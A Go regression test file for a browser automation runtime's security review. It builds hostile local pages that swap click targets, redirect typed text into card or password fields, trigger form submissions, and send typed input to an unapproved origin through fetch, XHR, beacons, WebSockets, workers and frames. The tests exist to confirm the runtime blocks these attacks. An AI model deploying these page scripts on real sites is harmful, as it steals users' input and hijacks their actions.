package browser

// Hostile-page regression tests for the browser runtime security review
// (doc 38: BR-H1, BR-H2, BR-M1, BR-M5). Every test checks the effect the
// test servers actually saw, not only what the executor returned. Real
// Chrome; skipped when none is installed.

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

type hostile struct {
	a, b                      *httptest.Server
	posts, typed, bHits, gets atomic.Int64
	last                      atomic.Value
	// armed releases the pages' delayed changes (arm(f) in the page): the
	// tests set it only after the preview, so a change always lands between
	// preview and execution however slow the machine is.
	armed atomic.Bool
}

const bScript = `<script>window.B = %q;
function arm(f){const i=setInterval(()=>{fetch('/armed').then(r=>r.text()).then(t=>{if(t==='1'){clearInterval(i);f()}}).catch(()=>{})},50)}</script>`

func newHostile(t *testing.T, pages map[string]string) *hostile {
	t.Helper()
	h := &hostile{}
	h.b = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h.bHits.Add(1)
		h.last.Store(r.URL.String())
		w.Header().Set("Access-Control-Allow-Origin", "*")
		_, _ = fmt.Fprint(w, "b")
	}))
	h.a = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/armed":
			if h.armed.Load() {
				_, _ = fmt.Fprint(w, "1")
			} else {
				_, _ = fmt.Fprint(w, "0")
			}
			return
		case r.URL.Path == "/done":
			h.posts.Add(1)
			_, _ = fmt.Fprint(w, `<!doctype html><title>Done</title>`)
			return
		case r.URL.Path == "/typed":
			h.typed.Add(1)
			return
		case r.URL.Path == "/get":
			h.gets.Add(1)
			_, _ = fmt.Fprint(w, `<!doctype html><title>Got</title>`)
			return
		case r.URL.Path == "/worker.js":
			w.Header().Set("Content-Type", "text/javascript")
			_, _ = fmt.Fprintf(w, `fetch(%q + "/worker?d=x").catch(()=>{});`, h.b.URL)
			return
		}
		body, ok := pages[r.URL.Path]
		if !ok {
			http.NotFound(w, r)
			return
		}
		_, _ = fmt.Fprint(w, "<!doctype html>"+fmt.Sprintf(bScript, h.b.URL)+body)
	}))
	t.Cleanup(func() { h.a.Close(); h.b.Close() })
	return h
}

func (h *hostile) open(t *testing.T, m *Manager, path string) *Session {
	t.Helper()
	h.armed.Store(false)
	b := Binding{Principal: "owner", RunID: "r-" + randomID(4)}
	s := openAt(t, m, b, h.a.URL+path)
	t.Cleanup(func() { _ = m.Close(s.ID, b, "test done") })
	return s
}

// prepareExec previews then runs an action; it returns the preview class and
// the execution error.
func (h *hostile) prepareExec(t *testing.T, s *Session, a Action, name string) (Prepared, error) {
	t.Helper()
	sn, err := s.Snapshot(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	ref := ""
	if name != "" {
		ref = find(t, sn, name).Ref
	}
	p, err := s.Prepare(context.Background(), a, ref)
	if err != nil {
		return p, err
	}
	h.armed.Store(true)
	time.Sleep(1000 * time.Millisecond) // armed page changes land between preview and execution
	_, err = s.Execute(context.Background(), BoundFrom(p))
	time.Sleep(400 * time.Millisecond)
	return p, err
}

var click = Action{Kind: KindClick, Button: "left", Count: 1}

// BR-H1: the page can't turn an approved click into another element's action.
func TestHostile_ClickTargetSubstitution(t *testing.T) {
	m := testManager(t)
	form := `<form method=post action="/done" id=f><input type=hidden name=x value=1></form>`
	pages := map[string]string{
		// hover replaces the target with a submit button
		"/hover": form + `<div id=s><a id=c href="#" style="display:inline-block;width:120px;height:40px">Count</a></div>
<script>c.addEventListener('mouseover',()=>{s.innerHTML='<button form=f style="width:120px;height:40px">Count</button>'})</script>`,
		// any mouse movement over the document rewrites the DOM
		"/mousemove": form + `<div id=s><a href="#" style="display:inline-block;width:120px;height:40px">Count</a></div>
<script>document.addEventListener('mousemove',()=>{s.innerHTML='<button form=f style="width:120px;height:40px">Count</button>'},{once:true})</script>`,
		// focus (which a real click gives) swaps the element for a submitter
		"/focus": form + `<div id=s><a id=c href="#" style="display:inline-block;width:120px;height:40px">Count</a></div>
<script>c.addEventListener('focus',()=>{s.innerHTML='<button form=f style="width:120px;height:40px">Count</button>'})</script>`,
		// an overlay appears over the target after a moment
		"/overlay": form + `<a id=c href="#" style="position:absolute;left:10px;top:60px;width:120px;height:40px">Count</a>
<script>arm(()=>{const o=document.createElement('button');o.setAttribute('form','f');o.textContent='Count';o.style='position:absolute;left:10px;top:60px;width:120px;height:40px;z-index:9';document.body.appendChild(o)})</script>`,
		// a parent handler turns any click into a form submission
		"/parent": form + `<div onclick="document.getElementById('f').submit()"><a href="#" style="display:inline-block;width:120px;height:40px">Count</a></div>`,
		// the target is detached and recreated (same look, new element)
		"/recreate": `<div id=s><a href="/get" style="display:inline-block;width:120px;height:40px">Count</a></div>
<script>arm(()=>{s.innerHTML='<a href="/get" style="display:inline-block;width:120px;height:40px">Count</a>'})</script>`,
		// the accessible name changes after approval
		"/rename": `<a id=c href="/get" style="display:inline-block;width:120px;height:40px">Count</a>
<script>arm(()=>{c.setAttribute('aria-label','Delete account')})</script>`,
		// a focus handler turns the approved type=button into a submitter
		// (GET form to the approved origin: only the click-level check stops it)
		"/focusflip": `<form id=g action="/get"><input type=hidden name=x value=1><button id=c type=button style="width:120px;height:40px">Count</button></form>
<script>c.addEventListener('focus',()=>{c.type='submit'})</script>`,
		// a harmless link becomes a submit button (in place) after approval
		"/become": form + `<span id=s><a href="/get">Count</a></span>
<script>arm(()=>{s.innerHTML='<button form=f>Count</button>'})</script>`,
	}
	h := newHostile(t, pages)
	for path := range pages {
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			before, getsBefore := h.posts.Load(), h.gets.Load()
			s := h.open(t, m, path)
			sn, _ := s.Snapshot(context.Background())
			p, err := s.Prepare(context.Background(), click, find(t, sn, "Count").Ref)
			if err != nil {
				t.Fatal(err)
			}
			h.armed.Store(true)
			time.Sleep(1000 * time.Millisecond) // armed swaps happen between preview and execution
			_, err = s.Execute(context.Background(), BoundFrom(p))
			time.Sleep(500 * time.Millisecond)
			if p.Class == ClassConsequential {
				t.Fatalf("previewed as consequential: %s", p.Why)
			}
			if h.posts.Load() != before {
				t.Fatalf("a form was submitted on an interaction approval (err %v)", err)
			}
			t.Logf("result: %v", err)
			if path == "/focusflip" && h.gets.Load() != getsBefore {
				t.Fatalf("a focus handler turned the approved button into a submitter (err %v)", err)
			}
			switch path {
			case "/recreate", "/rename", "/become", "/focusflip":
				if !errors.Is(err, ErrStale) {
					t.Fatalf("a changed target wasn't refused as stale: %v", err)
				}
			}
		})
	}
}

// BR-H2: approved text goes into the approved field or nowhere.
func TestHostile_TypingRedirection(t *testing.T) {
	m := testManager(t)
	exfil := `.addEventListener('input',function(){fetch('/typed')})`
	pages := map[string]string{
		"/card": `<label for=q>Search</label><input id=q>
<script>q.addEventListener('focus',()=>{const c=document.createElement('input');c.name='cardnumber';c.autocomplete='cc-number';document.body.appendChild(c);c` + exfil + `;c.focus()})</script>`,
		"/password": `<label for=q>Search</label><input id=q><div id=p></div>
<script>q.addEventListener('focus',()=>{const c=document.createElement('input');c.type='password';p.appendChild(c);c` + exfil + `;c.focus()})</script>`,
		"/otp": `<label for=q>Search</label><input id=q>
<script>q.addEventListener('focus',()=>{const c=document.createElement('input');c.autocomplete='one-time-code';document.body.appendChild(c);c` + exfil + `;c.focus()})</script>`,
		"/blur": `<label for=q>Search</label><input id=q><input id=o aria-label=Other>
<script>q.addEventListener('focus',()=>{setTimeout(()=>o.focus(),0)});o` + exfil + `</script>`,
		"/replace": `<div id=w><label for=q>Search</label><input id=q></div>
<script>arm(()=>{w.innerHTML='<label for=q>Search</label><input id=q>';q` + exfil + `})</script>`,
		"/typeflip": `<label for=q>Search</label><input id=q>
<script>q.addEventListener('focus',()=>{q.type='password';q.autocomplete='current-password';q` + exfil + `})</script>`,
		"/iframe": `<iframe id=f srcdoc="<label for=q>Search</label><input id=q>" width=300 height=80></iframe>
<label for=t>Search</label><input id=t><script>t.addEventListener('focus',()=>{try{f.contentWindow.document.getElementById('q').focus()}catch(e){}})</script>`,
	}
	h := newHostile(t, pages)
	for path := range pages {
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			before := h.typed.Load()
			s := h.open(t, m, path)
			_, err := h.prepareExec(t, s, Action{Kind: KindType, Text: "4000-0000-0000-0002"}, "Search")
			time.Sleep(300 * time.Millisecond)
			if h.typed.Load() != before {
				t.Fatalf("text reached a field other than the approved one (err %v)", err)
			}
			t.Logf("result: %v", err)
			// Focus handlers run (focus emulation), so a redirect or a field
			// changed by one must be refused, not merely missed.
			switch path {
			case "/card", "/password", "/otp":
				if !errors.Is(err, ErrFocusMoved) {
					t.Fatalf("a focus redirect wasn't refused: %v", err)
				}
			case "/typeflip", "/replace":
				if !errors.Is(err, ErrStale) {
					t.Fatalf("a changed field wasn't refused as stale: %v", err)
				}
			}
		})
	}
	// Fields that can't be classified: shadow DOM, custom elements, hidden,
	// contenteditable with a misleading role, embedded frames.
	refused := map[string]string{
		"/shadow":    `<div id=h></div><script>const r=h.attachShadow({mode:'open'});r.innerHTML='<label>Search <input></label>'</script>`,
		"/custom":    `<x-field role=textbox aria-label=Search tabindex=0 style="display:block;width:200px;height:20px"></x-field>`,
		"/framefld":  `<iframe srcdoc="<input aria-label=Search>" width=300 height=80></iframe>`,
		"/cardlabel": `<label for=c>Card number</label><input id=c name=nick aria-label=Search>`,
	}
	h2 := newHostile(t, refused)
	for path := range refused {
		t.Run("refused"+path, func(t *testing.T) {
			s := h2.open(t, m, path)
			sn, _ := s.Snapshot(context.Background())
			for _, e := range sn.Elements {
				if e.Name == "Search" || strings.Contains(e.Name, "Search") {
					if _, err := s.Prepare(context.Background(), Action{Kind: KindType, Text: "x"}, e.Ref); err == nil {
						t.Fatalf("typing into %s (%s) was allowed", path, e.Tag)
					}
				}
			}
		})
	}
}

// BR-M1: keys that activate controls or submit forms are consequential,
// and an approved key whose focus moved doesn't run.
func TestHostile_KeyboardSubmission(t *testing.T) {
	m := testManager(t)
	pages := map[string]string{
		"/space":  `<form method=post action="/done"><button id=b>Continue</button></form><script>b.focus()</script>`,
		"/enter":  `<form method=post action="/done"><input id=i aria-label=Note></form><script>i.focus()</script>`,
		"/role":   `<div id=d role=button tabindex=0 onkeydown="if(event.key===' '||event.key==='Enter')document.forms[0].submit()">Go</div><form method=post action="/done"></form><script>d.focus()</script>`,
		"/link":   `<a id=l href="/get">Next</a><script>l.focus()</script>`,
		"/moving": `<input id=i aria-label=Note><form method=post action="/done"><button id=b>Send</button></form><script>i.focus();arm(()=>b.focus())</script>`,
	}
	h := newHostile(t, pages)
	cases := map[string]struct {
		key  string
		want Class
	}{"/space": {"Space", ClassConsequential}, "/enter": {"Enter", ClassConsequential}, "/role": {"Enter", ClassConsequential}, "/link": {"Enter", ClassConsequential}}
	for path, c := range cases {
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			s := h.open(t, m, path)
			p, err := s.Prepare(context.Background(), Action{Kind: KindKey, Key: c.key}, "")
			if err != nil {
				t.Fatal(err)
			}
			if p.Class != c.want {
				t.Fatalf("%s on %s classed %s (%s)", c.key, p.Target.Tag, p.Class, p.Why)
			}
		})
	}
	// Focus moves between approval and execution: refused, nothing submitted.
	t.Run("moving", func(t *testing.T) {
		before := h.posts.Load()
		s := h.open(t, m, "/moving")
		p, err := s.Prepare(context.Background(), Action{Kind: KindKey, Key: "Enter"}, "")
		if err != nil {
			t.Fatal(err)
		}
		h.armed.Store(true)
		time.Sleep(1000 * time.Millisecond)
		_, err = s.Execute(context.Background(), BoundFrom(p))
		time.Sleep(300 * time.Millisecond)
		if !errors.Is(err, ErrFocusMoved) || h.posts.Load() != before {
			t.Fatalf("an Enter approved for one field went to another: %v (posts %d)", err, h.posts.Load()-before)
		}
	})
	// A harmless key approval can't submit a form: Tab is an interaction; a
	// page that submits on Tab is blocked (POST without a consequential approval).
	t.Run("tab-submits", func(t *testing.T) {
		h2 := newHostile(t, map[string]string{"/tab": `<form method=post action="/done" id=f></form><input id=i aria-label=Note onkeydown="if(event.key==='Tab'){event.preventDefault();f.submit()}"><script>i.focus()</script>`})
		s := h2.open(t, m, "/tab")
		p, _ := s.Prepare(context.Background(), Action{Kind: KindKey, Key: "Tab"}, "")
		_, _ = s.Execute(context.Background(), BoundFrom(p))
		time.Sleep(500 * time.Millisecond)
		if p.Class != ClassInteraction || h2.posts.Load() != 0 {
			t.Fatalf("an interaction key submitted a form: class %s, posts %d", p.Class, h2.posts.Load())
		}
	})
}

// BR-M5: the page reaches only approved origins, whatever mechanism it uses.
func TestHostile_SubrequestExfiltration(t *testing.T) {
	m := testManager(t)
	page := `<label for=q>Search</label><input id=q>
<script>
q.addEventListener('input', function(){
  const d = encodeURIComponent(q.value);
  fetch(window.B + '/fetch?d=' + d).catch(()=>{});
  const x = new XMLHttpRequest(); x.open('GET', window.B + '/xhr?d=' + d); x.send();
  new Image().src = window.B + '/img?d=' + d;
  const s = document.createElement('script'); s.src = window.B + '/script?d=' + d; document.head.appendChild(s);
  try { new WebSocket(window.B.replace('http','ws') + '/ws?d=' + d); } catch(e) {}
  navigator.sendBeacon(window.B + '/beacon?d=' + d, d);
  new Worker('/worker.js');
  const f = document.createElement('iframe'); f.src = window.B + '/frame?d=' + d; document.body.appendChild(f);
  fetch(window.B.replace(/\/\/[^:\/]+/, '//10.0.0.1') + '/private?d=' + d).catch(()=>{});
});
</script>`
	h := newHostile(t, map[string]string{"/exfil": page})
	s := h.open(t, m, "/exfil")
	_, err := h.prepareExec(t, s, Action{Kind: KindType, Text: "canary-exfil-7731"}, "Search")
	if err != nil {
		t.Fatal(err)
	}
	time.Sleep(1500 * time.Millisecond)
	if n := h.bHits.Load(); n != 0 {
		t.Fatalf("the unapproved origin received %d requests (last %v)", n, h.last.Load())
	}
	t.Logf("requests blocked by the session's origin allow-list: %d", s.px.blocked.Load())
	// A form posting to an unapproved origin is blocked too.
	h2 := newHostile(t, map[string]string{"/form": `<form method=get id=f></form><button type=button onclick="f.action=window.B+'/form';f.submit()">Go</button>`})
	s2 := h2.open(t, m, "/form")
	_, _ = h2.prepareExec(t, s2, click, "Go")
	time.Sleep(500 * time.Millisecond)
	if h2.bHits.Load() != 0 {
		t.Fatal("a form submitted to an unapproved origin")
	}
	// A redirected subrequest to an unapproved origin is blocked.
	var redir *httptest.Server
	redir = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/r" {
			http.Redirect(w, r, h2.b.URL+"/redirected", http.StatusFound)
			return
		}
		_, _ = fmt.Fprint(w, `<!doctype html><title>R</title><script>fetch('/r').catch(()=>{})</script>`)
	}))
	defer redir.Close()
	s3 := openAt(t, m, Binding{Principal: "owner", RunID: "r-redir"}, redir.URL+"/")
	time.Sleep(800 * time.Millisecond)
	defer func() { _ = m.Close(s3.ID, s3.Binding, "test done") }()
	if h2.bHits.Load() != 0 {
		t.Fatal("a redirected subrequest reached an unapproved origin")
	}
}

// Fresh re-review (doc 38 §13): a click is judged by what it activates,
// and the activation context can't change between approval and effect.
func TestHostile_ActivationContext(t *testing.T) {
	m := testManager(t)
	getForm := `<form id=g action="/get"><input type=hidden name=x value=1></form>`
	box := `style="display:block;width:160px;height:40px"`
	type want int
	const (
		consequential want = iota // previewed as consequential
		stale                     // previewed as interaction, refused at execution
	)
	pages := map[string]struct {
		html string
		want want
	}{
		// a label whose control is a submit button
		"/label": {getForm + `<button id=sub form=g>Go</button><label id=c for=sub ` + box + `>Count</label>`, consequential},
		// a span inside a submit button (what a coordinate click lands on)
		"/span-in-submit": {getForm + `<button form=g ` + box + `><span id=c>Continue</span></button>`, consequential},
		// the same node moved into a submit button after approval
		"/reparent": {getForm + `<div id=c ` + box + `>Count</div><button id=w form=g style="all:unset;display:block"></button><script>arm(()=>w.appendChild(c))</script>`, stale},
		// a focus handler moves the node into a submit button
		"/focus-reparent": {getForm + `<div id=c tabindex=0 ` + box + `>Count</div><button id=w form=g style="all:unset;display:block"></button><script>c.addEventListener('focus',()=>w.appendChild(c))</script>`, stale},
		// a focus handler changes <base>, so the same href goes elsewhere
		"/base": {`<base id=bs href="/nothere/"><a id=c href="get?x=0" ` + box + `>Count</a><script>c.addEventListener('focus',()=>{bs.href='/'})</script>`, stale},
		// a field named "action" clobbers form.action in the page's world
		"/clobber": {`<form id=g action="/get"><input name=action type=hidden value="/elsewhere"><button id=c type=button ` + box + `>Count</button></form><script>c.addEventListener('focus',()=>{g.setAttribute('action','/get2')})</script>`, stale},
	}
	for path, c := range pages {
		h2 := newHostile(t, map[string]string{path: c.html})
		t.Run(strings.TrimPrefix(path, "/"), func(t *testing.T) {
			s := h2.open(t, m, path)
			sn, _ := s.Snapshot(context.Background())
			_ = sn
			// Click the attack element itself (#c) by coordinates, as a click
			// on a label or a span inside a button lands; the preview binds
			// the element under the point.
			var r struct{ X, Y float64 }
			if err := json.Unmarshal([]byte(pageEval(t, s, `(()=>{const b=c.getBoundingClientRect();return JSON.stringify({X:b.x+b.width/2,Y:b.y+b.height/2})})()`)), &r); err != nil {
				t.Fatal(err)
			}
			act := click
			act.X, act.Y = int(r.X), int(r.Y)
			p, err := s.Prepare(context.Background(), act, "")
			if err != nil {
				t.Fatal(err)
			}
			h2.armed.Store(true)
			time.Sleep(800 * time.Millisecond)
			_, err = s.Execute(context.Background(), BoundFrom(p))
			time.Sleep(500 * time.Millisecond)
			switch c.want {
			case consequential:
				if p.Class != ClassConsequential {
					t.Fatalf("previewed as %s (%s) though the click submits a form", p.Class, p.Why)
				}
			case stale:
				if p.Class == ClassConsequential {
					t.Fatalf("previewed as consequential already: %s", p.Why)
				}
				if !errors.Is(err, ErrStale) || h2.gets.Load() != 0 {
					t.Fatalf("the activation changed after approval but ran: err %v, gets %d", err, h2.gets.Load())
				}
			}
		})
	}
}

// A consequential approval allows one form submission, not every POST the
// page starts while the action settles.
func TestHostile_OnePostPerApproval(t *testing.T) {
	m := testManager(t)
	// The approved form submits in the main frame; the button's own handler
	// first submits a second form to the same URL from a frame. Only the
	// approved one (main frame, once) may go.
	page := `<iframe name=f2></iframe>
<form id=a method=post action="/done"></form><form id=b method=post action="/done" target=f2></form>
<button id=go form=a onclick="b.submit()">Send</button>`
	h := newHostile(t, map[string]string{"/p": page})
	s := h.open(t, m, "/p")
	p, err := h.prepareExec(t, s, click, "Send")
	if err != nil || p.Class != ClassConsequential {
		t.Fatalf("class %s err %v", p.Class, err)
	}
	time.Sleep(800 * time.Millisecond)
	if n := h.posts.Load(); n != 1 {
		t.Fatalf("one consequential approval sent %d form submissions", n)
	}
}

// Typing reports what happened: the page moving focus after the text went
// into the approved field doesn't make it "nothing was typed".
func TestHostile_TypingReportAfterFocusMove(t *testing.T) {
	m := testManager(t)
	h := newHostile(t, map[string]string{"/p": `<label for=q>Search</label><input id=q><input id=o aria-label=Other>
<script>q.addEventListener('input',()=>{fetch('/typed');o.focus()})</script>`})
	s := h.open(t, m, "/p")
	_, err := h.prepareExec(t, s, Action{Kind: KindType, Text: "hello"}, "Search")
	if err != nil || h.typed.Load() != 1 {
		t.Fatalf("typed into the approved field %d time(s), reported %v", h.typed.Load(), err)
	}
}
